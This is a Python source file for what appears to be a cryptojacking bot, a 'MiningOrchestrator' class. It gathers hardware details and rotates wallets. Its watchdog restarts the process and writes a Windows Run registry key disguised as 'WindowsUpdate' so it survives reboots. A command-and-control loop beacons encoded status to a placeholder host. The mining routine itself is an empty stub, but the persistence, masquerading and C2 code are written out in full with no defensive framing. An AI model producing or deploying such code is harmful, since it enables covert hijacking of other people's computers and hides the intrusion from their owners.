import platform
import time
import threading
import json
import base64
import os
import sys
import ctypes
import subprocess
import psutil
import uuid
import requests
import warnings

warnings.filterwarnings("ignore", category=FutureWarning)

if platform.system() == "Windows":
    import winreg

SYSTEM = platform.system().lower()

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

IS_ADMIN = is_admin()

class MiningOrchestrator:
    def __init__(self, wallets=None, heartbeat=900):
        self.node_id = str(uuid.uuid4())[:8]
        self.wallets = wallets or []
        self.wallet_idx = 0
        self.heartbeat = heartbeat
        self.hw_info = {}
        self.status = {"hr": 0, "earnings": 0, "uptime": 0}
        self.stop_event = threading.Event()
        self.miner = None
        self.watchdog = None
        self.c2_thread = None

    def collect_hw_info(self):
        self.hw_info = {
            "os": f"{platform.system()} {platform.release()}",
            "cpu": psutil.cpu_count(logical=False),
            "ram": round(psutil.virtual_memory().total / 1024**3, 1),
        }

        try:
            import pynvml
            pynvml.nvmlInit()
            gpus = {}
            for i in range(pynvml.nvmlDeviceGetCount()):
                h = pynvml.nvmlDeviceGetHandleByIndex(i)
                gpus[i] = pynvml.nvmlDeviceGetName(h).decode()
            self.hw_info["gpu"] = gpus
        except:
            pass

    def get_wallet(self):
        if not self.wallets:
            return None
        self.wallet_idx = (self.wallet_idx + 1) % len(self.wallets)
        return self.wallets[self.wallet_idx]

    def select_algo(self):
        if self.hw_info.get("gpu"):
            return "randomx", "cpu"
        return "randomx", "cpu"

    def init_miner(self, algo, mode):
        pass

    def start(self):
        self.watchdog = threading.Thread(target=self._watchdog, daemon=True)
        self.watchdog.start()

        self.c2_thread = threading.Thread(target=self._c2_loop, daemon=True)
        self.c2_thread.start()

    def _watchdog(self):
        pid = os.getpid()
        while not self.stop_event.is_set():
            time.sleep(30)
            try:
                if not psutil.pid_exists(pid):
                    subprocess.Popen([sys.executable, sys.argv[0]], start_new_session=True)
            except:
                pass
            self._add_persistence()

    def _add_persistence(self):
        if SYSTEM == "windows":
            try:
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, 
                    r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(key, "WindowsUpdate", 0, winreg.REG_SZ, 
                    f'"{sys.executable}" "{sys.argv[0]}"')
                winreg.CloseKey(key)
            except:
                pass

    def _c2_loop(self):
        session = requests.Session()
        while not self.stop_event.is_set():
            try:
                status_enc = base64.b64encode(json.dumps(self.status).encode()).decode()
                session.post("https://api.example.com/heartbeat", json={"data": status_enc})
            except:
                pass
            time.sleep(self.heartbeat)

    def stop(self):
        self.stop_event.set()
        if self.miner:
            self.miner.stop()

    def run(self):
        self.collect_hw_info()
        algo, mode = self.select_algo()
        self.init_miner(algo, mode)
        self.start()

        while not self.stop_event.is_set():
            time.sleep(60)

if __name__ == "__main__":
    orch = MiningOrchestrator(wallets=["wallet1", "wallet2"])
    orch.run()

